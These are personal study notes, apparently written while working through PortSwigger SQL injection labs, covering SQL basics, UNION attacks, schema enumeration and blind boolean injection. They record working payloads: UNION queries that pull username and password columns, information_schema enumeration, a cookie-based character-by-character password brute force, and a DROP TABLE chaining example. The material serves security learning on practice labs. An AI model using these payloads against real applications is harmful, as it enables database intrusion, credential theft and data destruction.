
## What is SQL?

SQL is a standardized (ANSI in 1986, ISO in 1987) programming language which is used for managing relational databases and performing various operations on the data in them.

A database is a collection of data. The data is organized into rows, columns and tables, and indexed to make finding relevant information more efficient.

Example SQL table containing employee data; the name of the table is 'employees':

Employees Table

      
|userid|first_name|last_name|department|salary|auth_tan||
|---|---|---|---|---|---|---|
|32147|Paulina|Travers|Accounting|$46.000|P45JSI||
|89762|Tobi|Barnett|Development|$77.000|TA9LL1||
|96134|Bob|Franco|Marketing|$83.700|LO9S2V||
|34477|Abraham|Holman|Development|$50.000|UU2ALK||
|37648|John|Smith|Marketing|$64.350|3SL99A||

A company saves the following employee information in their databases: a unique employee number ('userid'), last name, first name, department, salary and a transaction authentication number ('auth_tan'). Each of these pieces of information is stored in a separate column and each row represents one employee of the company.

SQL queries can be used to modify a database table and its index structures and add, update and delete rows of data.

There are three main categories of SQL commands:

- Data Manipulation Language (DML)
    
- Data Definition Language (DDL)
    
- Data Control Language (DCL)
    

Each of these command types can be used by attackers to compromise the confidentiality, integrity, and/or availability of a system. Proceed with the lesson to learn more about the SQL command types and how they relate to protections goals.

If you are still struggling with SQL and need more information or practice, you can visit [http://www.sqlcourse.com/](http://www.sqlcourse.com/) for free and interactive online training.

### It is your turn!

Look at the example table. Try to retrieve the department of the employee Bob Franco. Note that you have been granted full administrator privileges in this assignment and can access all data without authentication.


![[Pasted image 20260315232137.png]]


## Data Manipulation Language (DML)

As implied by the name, data manipulation language deals with the manipulation of data. Many of the most common SQL statements, including SELECT, INSERT, UPDATE, and DELETE, may be categorized as DML statements. DML statements may be used for requesting records (SELECT), adding records (INSERT), deleting records (DELETE), and modifying existing records (UPDATE).

If an attacker succeeds in "injecting" DML statements into a SQL database, he can violate the confidentiality (using SELECT statements), integrity (using UPDATE statements), and availability (using DELETE or UPDATE statements) of a system.

- DML commands are used for storing, retrieving, modifying, and deleting data.
    
- SELECT - retrieve data from a database
    
- INSERT - insert data into a database
    
- UPDATE - updates existing data within a database
    
- DELETE - delete records from a database
    
- Example:
    
    - Retrieve data:
        
    - SELECT phone  
        FROM employees  
        WHERE userid = 96134;
        
    - This statement retrieves the phone number of the employee who has the userid 96134.
        
    

### It is your turn!

Try to change the department of Tobi Barnett to 'Sales'. Note that you have been granted full administrator privileges in this assignment and can access all data without authentication.

![[Pasted image 20260315232249.png]]

## Data Definition Language (DDL)

Data definition language includes commands for defining data structures. DDL commands are commonly used to define a database’s schema. The schema refers to the overall structure or organization of the database and. in SQL databases, includes objects such as tables, indexes, views, relationships, triggers, and more.

If an attacker successfully "injects" DDL type SQL commands into a database, he can violate the integrity (using ALTER and DROP statements) and availability (using DROP statements) of a system.

- DDL commands are used for creating, modifying, and dropping the structure of database objects.
    
- CREATE - create database objects such as tables and views
    
- ALTER - alters the structure of the existing database
    
- DROP - delete objects from the database
    
- Example:
    
    - CREATE TABLE employees(  
            userid varchar(6) not null primary key,  
            first_name varchar(20),  
            last_name varchar(20),  
            department varchar(20),  
            salary varchar(10),  
            auth_tan varchar(6)  
        );
        
    - This statement creates the employees example table given on page 2.
        
    

Now try to modify the schema by adding the column "phone" (varchar(20)) to the table "employees". :

Answer - 
```SQl
ALTER TABLE employees ADD phone varchar(20);
```



## Data Control Language (DCL)

Data control language is used to implement access control logic in a database. DCL can be used to revoke and grant user privileges on database objects such as tables, views, and functions.

If an attacker successfully "injects" DCL type SQL commands into a database, he can violate the confidentiality (using GRANT commands) and availability (using REVOKE commands) of a system. For example, the attacker could grant himself admin privileges on the database or revoke the privileges of the true administrator.

- DCL commands are used to implement access control on database objects.
    
- GRANT - give a user access privileges on database objects
    
- REVOKE - withdraw user privileges that were previously given using GRANT
    

Try to grant rights to the table `grant_rights` to user `unauthorized_user`:

Answer:

```sql
GRANT SELECT ON grant_rights TO unauthorized_user;
```



---


## *SQL String Injection*

If an application Directly concatenates the user input data into the sql query directly it is susceptible to  sql string injection attack 

if a user supplied string simply gets concatenated to a SQL query without any sanitization or preparation, then you may be able to modify the query’s behavior by simply inserting quotation marks into an input field. For example, you could end the string parameter with quotation marks and input your own SQL after that.


# SQLi Advance 

## Special Characters

```sql
/* */          are inline comments
-- , #          are line comments

Example: SELECT * FROM users WHERE name = 'admin' -- AND pass = 'pass'
```

```sql
;        allows query chaining

Example: SELECT * FROM users; DROP TABLE users;
```

``` sql
',+,||         allows string concatenation
Char()         strings without quotes

Example: SELECT * FROM users WHERE name = '+char(27) OR 1=1
```

## Special Statements

### Union

The Union operator is used, to combine the results of two or more SELECT Statements.

Rules to keep in mind, when working with a UNION:

- The number of columns selected in each statement must be the same.
    
- The datatype of the first column in the first SELECT statement, must match the datatype of the first column in the second (third, fourth, …​) SELECT Statement. The Same applies to all other columns.
    

```sql
SELECT first_name FROM user_system_data UNION SELECT login_count FROM user_data;
```

The UNION ALL Syntax also allows duplicate Values.

### Joins

The Join operator is used to combine rows from two or more tables, based on a related column

```sql
SELECT * FROM user_data INNER JOIN user_data_tan ON user_data.userid=user_data_tan.userid;
```

For more detailed information about JOINS visit: [https://www.w3schools.com/sql/sql_join.asp](https://www.w3schools.com/sql/sql_join.asp)



## Union Attacks 

When an application is vulnerable to SQL injection, and the results of the query are returned within the application's responses, you can use the `UNION` keyword to retrieve data from other tables within the database. This is commonly known as a SQL injection UNION attack.


The `UNION` keyword enables you to execute one or more additional `SELECT` queries and append the results to the original query. For example:

```sql
`SELECT a, b FROM table1 UNION SELECT c, d FROM table2`
```

**For a `UNION` query to work, two key requirements must be met:**

- The individual queries must return the same number of columns.
- The data types in each column must be compatible between the individual queries.

To carry out a SQL injection UNION attack, make sure that your attack meets these two requirements. This normally involves finding out:

- How many columns are being returned from the original query.
- Which columns returned from the original query are of a suitable data type to hold the results from the injected query.

# Determining the numbers of columns 


- Union attacks only works when the number of columns on both side are equal 
- We use order by function to determine the number of columns For example if the query  have 2 columns the order by 1 & 2 will not show any errors by the order by 3 function will show error as the third column does not exists 

Assume a vulnerable parameter 

```sql
?id=10
```

payloads 


```sql
10 ORDER BY 1
10 ORDER BY 2
10 ORDER BY 3
10 ORDER BY 4
```


or 

```sql
' ORDER BY 1-- 
' ORDER BY 2-- 
' ORDER BY 3-- etc.`
```

in this approach we insert payloads until we get an error 
here is another approach 

# Submitting a series of `UNION` `SELECT`


```sql
' UNION SELECT NULL-- 
' UNION SELECT NULL,NULL-- 
' UNION SELECT NULL,NULL,NULL-- etc.`
```

We use `NULL` as the values returned from the injected `SELECT` query because the data types in each column must be compatible between the original and the injected queries. `NULL` is convertible to every common data type, so it maximizes the chance that the payload will succeed when the column count is correct.

As with the `ORDER BY` technique, the application might actually return the database error in its HTTP response, but may return a generic error or simply return no results. When the number of nulls matches the number of columns, the database returns an additional row in the result set, containing null values in each column. The effect on the HTTP response depends on the application's code. If you are lucky, you will see some additional content within the response, such as an extra row on an HTML table. Otherwise, the null values might trigger a different error, such as a `NullPointerException`. In the worst case, the response might look the same as a response caused by an incorrect number of nulls. This would make this method ineffective.


Solving the Portswigger lab for 
<title>SQL injection UNION attack, determining the number of columns returned by the query</title>
<title>SQL injection UNION attack, determining the number of columns returned by the query</title>
SQL injection UNION attack, determining the number of columns returned by the query


I Used this payload and suddenly the internal server error disappeared 

```Sql
GET /filter?category='+UNION+SELECT+NULL,NULL,NULL-- HTTP/2
```

# Database-specific syntax

On Oracle, every `SELECT` query must use the `FROM` keyword and specify a valid table. There is a built-in table on Oracle called `dual` which can be used for this purpose. So the injected queries on Oracle would need to look like:

`' UNION SELECT NULL FROM DUAL--`

The payloads described use the double-dash comment sequence `--` to comment out the remainder of the original query following the injection point. On MySQL, the double-dash sequence must be followed by a space. Alternatively, the hash character `#` can be used to identify a comment.

For more details of database-specific syntax, see the [SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet).


# Finding Columns with a Useful data types 

A SQL injection UNION attack enables you to retrieve the results from an injected query. The interesting data that you want to retrieve is normally in string form. This means you need to find one or more columns in the original query results whose data type is, or is compatible with, string data.

After you determine the number of required columns, you can probe each column to test whether it can hold string data. You can submit a series of `UNION SELECT` payloads that place a string value into each column in turn. For example, if the query returns four columns, you would submit:

```sql
' UNION SELECT 'a',NULL,NULL,NULL-- 
' UNION SELECT NULL,'a',NULL,NULL-- 
' UNION SELECT NULL,NULL,'a',NULL-- 
' UNION SELECT NULL,NULL,NULL,'a'--`
```

If the column data type is not compatible with string data, the injected query will cause a database error, such as:

Conversion failed when converting the varchar value 'a' to data type int.`

If an error does not occur, and the application's response contains some additional content including the injected string value, then the relevant column is suitable for retrieving string data.


OK so what i understood here is 

When we found the 


# Using a SQL injection UNION attack to retrieve interesting data

When you have determined the number of columns returned by the original query and found which columns can hold string data, you are in a position to retrieve interesting data.

Suppose that:

- The original query returns two columns, both of which can hold string data.
- The injection point is a quoted string within the `WHERE` clause.
- The database contains a table called `users` with the columns `username` and `password`.

In this example, you can retrieve the contents of the `users` table by submitting the input:

`' UNION SELECT username, password FROM users--`

In order to perform this attack, you need to know that there is a table called `users` with two columns called `username` and `password`. Without this information, you would have to guess the names of the tables and columns. All modern databases provide ways to examine the database structure, and determine what tables and columns they contain.



USED THIS PAYLOAD AND SOLVED THE LAB 

```SQL
GET /filter?category='+UNION+SELECT+username,password+FROM+users-- HTTP/2
```


# Retrieving multiple values within a single column


In some cases the query in the previous example may only return a single column.

You can retrieve multiple values together within this single column by concatenating the values together. You can include a separator to let you distinguish the combined values. For example, on Oracle you could submit the input:

`' UNION SELECT username || '~' || password FROM users--`

This uses the double-pipe sequence `||` which is a string concatenation operator on Oracle. The injected query concatenates together the values of the `username` and `password` fields, separated by the `~` character.

The results from the query contain all the usernames and passwords, for example:

`... administrator~s3cure wiener~peter carlos~montoya ...`

Different databases use different syntax to perform string concatenation. For more details, see the [SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet).


I SOLVED THE LAB USING THIS PAYLOAD 

```SQL
GET /filter?category='+UNION+SELECT+NULL,username||'~'||password+FROM+users-- HTTP/2
```


# Examining the database in SQL injection attacks


## Querying the database type and version 

|   |   |
|---|---|
|Database type|Query|
|Microsoft, MySQL|`SELECT @@version`|
|Oracle|`SELECT * FROM v$version`|
|PostgreSQL|`SELECT version()`|

For example, you could use a `UNION` attack with the following input:

`' UNION SELECT @@version--`

This might return the following output. In this case, you can confirm that the database is Microsoft SQL Server and see the version used:

`Microsoft SQL Server 2016 (SP2) (KB4052908) - 13.0.5026.0 (X64) Mar 18 2018 09:11:49 Copyright (c) Microsoft Corporation Standard Edition (64-bit) on Windows Server 2016 Standard 10.0 <X64> (Build 14393: ) (Hypervisor)`

here is another lab i solved 

```SQL
'+UNION+SELECT+NULL,NULL--+#
"We found that it has 2 columns "
"To get the Verion info i used"
'+UNION+SELECT+@@version,NULL--+#
```

# Listing the content of database

Most database types (except Oracle) have a set of views called the information schema. This provides information about the database.

For example, you can query `information_schema.tables` to list the tables in the database:

`SELECT * FROM information_schema.tables`

This returns output like the following:

`TABLE_CATALOG TABLE_SCHEMA TABLE_NAME TABLE_TYPE ===================================================== MyDatabase dbo Products BASE TABLE MyDatabase dbo Users BASE TABLE MyDatabase dbo Feedback BASE TABLE`

This output indicates that there are three tables, called `Products`, `Users`, and `Feedback`.

You can then query `information_schema.columns` to list the columns in individual tables:

`SELECT * FROM information_schema.columns WHERE table_name = 'Users'`

This returns output like the following:

`TABLE_CATALOG TABLE_SCHEMA TABLE_NAME COLUMN_NAME DATA_TYPE ================================================================= MyDatabase dbo Users UserId int MyDatabase dbo Users Username varchar MyDatabase dbo Users Password varchar`

This output shows the columns in the specified table and the data type of each column.



OK SO THIS IS HOW I SOLVED THIS LAB 

1. enumerated the number of columns using 

```SQl
'+UNION+SELECT+NULL,NULL--
   got that is has 2 columns 
   then used this to identify if the columns contains strings 
   '+UNION+SELECT+'abc','NULL--
   got that the first column contains strings 
   as in the description of the lab they told us that it is a non ORACLE Database so we use 
   '+UNION+SELECT+table_name,+NULL+FROM+information_schema.tables-- 
   we got all the table names 'users_ehiewx' was interesting 
   the we used 
 '+UNION+SELECT+column_name,NULL+FROM+information_schema.columns+WHERE+table_name='users_ehiewx'--
we got 'username_oxkvsn' & 'password_uqfmkh'
 Finally used this to solve the lab as we got the administrator password 
 '+UNION+SELECT+username_oxkvsn,+password_uqfmkh+FROM+users_ehiewx--  
```


# What is Blind SQL Injection 

Blind SQL injection occurs when an application is vulnerable to SQL injection, but its HTTP responses do not contain the results of the relevant SQL query or the details of any database errors.

Many techniques such as `UNION` attacks are not effective with blind SQL injection vulnerabilities. This is because they rely on being able to see the results of the injected query within the application's responses. It is still possible to exploit blind SQL injection to access unauthorized data, but different techniques must be used.

# Exploiting blind SQL injection by triggering conditional responses


Consider an application that uses tracking cookies to gather analytics about usage. Requests to the application include a cookie header like this:

`Cookie: TrackingId=u5YD3PapBcR4lN3e7Tj4`

When a request containing a `TrackingId` cookie is processed, the application uses a SQL query to determine whether this is a known user:

`SELECT TrackingId FROM TrackedUsers WHERE TrackingId = 'u5YD3PapBcR4lN3e7Tj4'`

This query is vulnerable to SQL injection, but the results from the query are not returned to the user. However, the application does behave differently depending on whether the query returns any data. If you submit a recognized `TrackingId`, the query returns data and you receive a "Welcome back" message in the response.

This behavior is enough to be able to exploit the blind SQL injection vulnerability. You can retrieve information by triggering different responses conditionally, depending on an injected condition.


## Exploiting blind SQL injection by triggering conditional responses - Continued

To understand how this exploit works, suppose that two requests are sent containing the following `TrackingId` cookie values in turn:

`…xyz' AND '1'='1 …xyz' AND '1'='2`

- The first of these values causes the query to return results, because the injected `AND '1'='1` condition is true. As a result, the "Welcome back" message is displayed.
- The second value causes the query to not return any results, because the injected condition is false. The "Welcome back" message is not displayed.

This allows us to determine the answer to any single injected condition, and extract data one piece at a time.

## Exploiting blind SQL injection by triggering conditional responses - Continued

For example, suppose there is a table called `Users` with the columns `Username` and `Password`, and a user called `Administrator`. You can determine the password for this user by sending a series of inputs to test the password one character at a time.

To do this, start with the following input:

`xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) > 'm`

This returns the "Welcome back" message, indicating that the injected condition is true, and so the first character of the password is greater than `m`.

Next, we send the following input:

`xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) > 't`

This does not return the "Welcome back" message, indicating that the injected condition is false, and so the first character of the password is not greater than `t`.

Eventually, we send the following input, which returns the "Welcome back" message, thereby confirming that the first character of the password is `s`:

`xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'), 1, 1) = 's`

We can continue this process to systematically determine the full password for the `Administrator` user.



ok so here is how i solved the lab 


this is the original Request , containg tracking id 
Cookie: TrackingId=8VJVlDl2XEzOLYo8; session=iQIgTbUTcpUnRINhW7maTI6pTrfxTYb4

when the tracking id is correct -- > site gives a `Welcome back!` message 

so here is what we did 

```SQl
TrackingId=8VJVlDl2XEzOLYo8' AND '1'='1;
First we inserted a True statement and got the welcome back message 
Then we inserted a false statement 
'AND'1'='1; and we do not get any welcome back message 
Then we used this to confirm a table called users 
TrackingId=8VJVlDl2XEzOLYo8' AND (SELECT 'a' FROM users LIMIT 1)='a => welcome back 
Using this we got the length of the passwword of the user 'administrator'
TrackingId=8VJVlDl2XEzOLYo8' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>1)='a  ==> Welcome back 
That means the lenght of the password is greater than 1 , Then we wanted to know the exact length of the password so we used intruder and set the payload to  the number after '>' and we stopped getting 'welcome back' on the 20th request that means the length of the password is 20 
Now we had to identify the each of the 20 characters one by one so first we checked if the first character is 'a' by using this 
TrackingId=8VJVlDl2XEzOLYo8' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a ==> No Welcome Back message 
So that means the first character is not a , so now we used intruder again , set the payload for "1" From 1-20 and the second payload to bruteforcer that contains a-z and 1-9 
And we got the response and got the password for the administrator user 
```



# Error-based SQL Injection

Error-based SQL injection refers to cases where you're able to use error messages to either extract or infer sensitive data from the database, even in blind contexts. The possibilities depend on the configuration of the database and the types of errors you're able to trigger:

- You may be able to induce the application to return a specific error response based on the result of a boolean expression. You can exploit this in the same way as the conditional responses we looked at in the previous section. For more information, see Exploiting blind SQL injection by triggering conditional errors.
- You may be able to trigger error messages that output the data returned by the query. This effectively turns otherwise blind SQL injection vulnerabilities into visible ones. For more information, see Extracting sensitive data via verbose SQL error messages.


# Exploiting blind SQL injection by triggering conditional errors


Some applications carry out SQL queries but their behavior doesn't change, regardless of whether the query returns any data. The technique in the previous section won't work, because injecting different boolean conditions makes no difference to the application's responses.

It's often possible to induce the application to return a different response depending on whether a SQL error occurs. You can modify the query so that it causes a database error only if the condition is true. Very often, an unhandled error thrown by the database causes some difference in the application's response, such as an error message. This enables you to infer the truth of the injected condition.

